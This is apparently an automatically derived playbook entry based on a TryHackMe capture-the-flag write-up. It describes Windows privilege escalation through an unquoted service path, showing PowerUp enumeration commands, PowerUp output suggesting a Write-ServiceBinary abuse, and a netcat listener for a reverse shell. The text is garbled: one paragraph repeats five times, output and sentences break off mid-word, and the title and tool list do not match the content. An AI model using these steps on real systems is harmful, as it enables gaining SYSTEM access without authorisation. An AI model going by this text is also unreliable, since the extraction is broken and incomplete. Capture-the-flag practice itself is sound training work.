# RDP

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3290828052F3F3A5`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/TryHackMe/Quotient/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/Quotient/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Luckily, there isn't any active AntiVirus here, so we can run this without any modification: We get the following output: We can see that there is an unquoted service path vulnerability with the "Development Service" service

## Concept

Luckily, there isn't any active AntiVirus here, so we can run this without any modification: We get the following output: We can see that there is an unquoted service path vulnerability with the "Development Service" service

## Objective

Reproduce the documented solution for RDP and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PowerUp
- PowerUp (command 2)
- Payload Execution

## Tools

netcat, python, file, sage

## Phases

### analysis: PowerUp

Luckily, there isn't any active AntiVirus here, so we can run this without any modification: We get the following output: We can see that there is an unquoted service path vulnerability with the "Development Service" service

Documented artifact:
Import-Module .\PowerUp.ps1
Invoke-AllChecks

### analysis: PowerUp (command 2)

Luckily, there isn't any active AntiVirus here, so we can run this without any modification: We get the following output: We can see that there is an unquoted service path vulnerability with the "Development Service" service

Documented artifact:
ServiceName    : Development Service
Path           : C:\Program Files\Development Files\Devservice Files\Service.exe
ModifiablePath : @{ModifiablePath=C:\; IdentityReference=BUILTIN\Users; 
                 Permissions=AppendData/AddSubdirectory}
StartName      : LocalSystem
AbuseFunction  : Write-ServiceBinary -Name 'Development Service' -Path 
CanRestart     : False
Name           : Development Service
Check          : Unquoted Service Paths

ServiceName    : Development Service
Path           : C:\Program Files\Development Files\Devservice Files\Service.exe
ModifiablePath : @{ModifiablePath=C:\; IdentityReference=BUILTIN\Users; Permissions=WriteData/AddFile}
StartName      : LocalSystem
AbuseFunction  : Write-ServiceBinary -Name 'Development Service' -Path 
CanRestart     : False
Name           : Development Service
Check          : Unquoted Service Paths

ServiceName    : Development Service
Path           : C:\Program Files\Development Files\Devservice Files\Service.exe
ModifiablePath : @{ModifiablePath=C:\Program Files\Development Files; IdentityReference=BUILTIN\Users; 
                 Permissions=System.Object[]}
StartName      : LocalSystem
AbuseF

### analysis: Payload Execution

When we look at the Services gui utility on windows or look at the "Development Service" information with sc qc "Development Service" in cmd.exe, we can see the following information: AUTO_START indicates that this will start automatically on boot. LocalSystem indicates that this will start as the system user, which has admin access. Thus, we can start a listener for the reverse shell on our local machine: nc -lvnp 13367 You can also get a (somewhat) interactive reverse shell with rlwrap nc -lvn

**Expected:** [SC] QueryServiceConfig SUCCESS

SERVICE_NAME: Development Service
        TYPE               : 10  WIN32_OWN_PROCESS 
        START_TYPE         : 2   AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : C:\Program Files\Development Files\Devservice Files\Service.exe
        LOAD_ORDER_GROUP   : 
        TAG                : 0
        DISPLAY_NAME       : Developmenet Service
        DEPENDENCIES       : 
        SERVICE_START_NAME : LocalSystem

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/TryHackMe/Quotient/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/Quotient/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
